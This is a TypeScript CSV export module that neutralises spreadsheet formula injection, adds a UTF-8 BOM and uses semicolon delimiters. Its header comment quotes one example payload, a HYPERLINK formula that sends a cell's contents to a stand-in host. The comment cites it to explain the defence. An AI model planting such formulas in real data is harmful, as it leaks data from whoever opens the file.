/**
 * CSV export.
 *
 * Two things here are not decoration.
 *
 * FORMULA INJECTION. A spreadsheet treats a cell beginning =, +, - or @ as a
 * formula. A product name of `=HYPERLINK("http://x/?"&A1,"click")` sitting in a
 * database becomes a live exfiltration link the moment an administrator opens
 * the export, and nothing in the database or the API was compromised to do it.
 * Prefixing a single quote neutralises it. This is an output-boundary problem,
 * so it is fixed at the output boundary.
 *
 * ENCODING. Excel reads a BOM-less UTF-8 CSV in the system codepage, which
 * turns every non-ASCII name into mojibake. The BOM is three bytes that save a
 * support conversation.
 */

/** Looks like a formula, and is not simply a negative number. */
const FORMULA_START = /^[\s]*[=+\-@\t\r]/;
const PLAIN_NUMBER = /^-?\d+(?:[.,]\d+)?$/;

export function escapeCell(value: unknown): string {
  let text: string;
  if (value == null) text = '';
  else if (value instanceof Date) text = value.toISOString();
  else if (typeof value === 'object') text = JSON.stringify(value);
  else text = String(value);

  // `-42` is a number a spreadsheet should keep as a number; `-2+3` is not.
  if (FORMULA_START.test(text) && !PLAIN_NUMBER.test(text)) text = `'${text}`;

  return `"${text.replace(/"/g, '""')}"`;
}

export interface CsvFile {
  name: string;
  mime: 'text/csv;charset=utf-8';
  content: string;
  /** True when the rows are a truncated view — the caller must say so. */
  partial: boolean;
  rowCount: number;
}

export function toCsv(
  rows: Record<string, unknown>[],
  opts: { labels?: string[]; partial?: boolean; name?: string } = {},
): CsvFile {
  // Union of keys across rows, not just the first row's: a nullable column
  // absent from row 0 would otherwise drop out of the file entirely.
  const labels = opts.labels ?? [...new Set(rows.flatMap(r => Object.keys(r)))];

  // Semicolon delimiter. Excel's CSV parser follows the machine's list
  // separator, which is ';' across most of Europe, and a comma-delimited file
  // lands there as one column per row.
  const lines = [
    labels.map(escapeCell).join(';'),
    ...rows.map(row => labels.map(l => escapeCell(row[l])).join(';')),
  ];

  return {
    name: opts.name ?? `export-${new Date().toISOString().slice(0, 10)}.csv`,
    mime: 'text/csv;charset=utf-8',
    content: '﻿' + lines.join('\r\n'),
    partial: Boolean(opts.partial),
    rowCount: rows.length,
  };
}
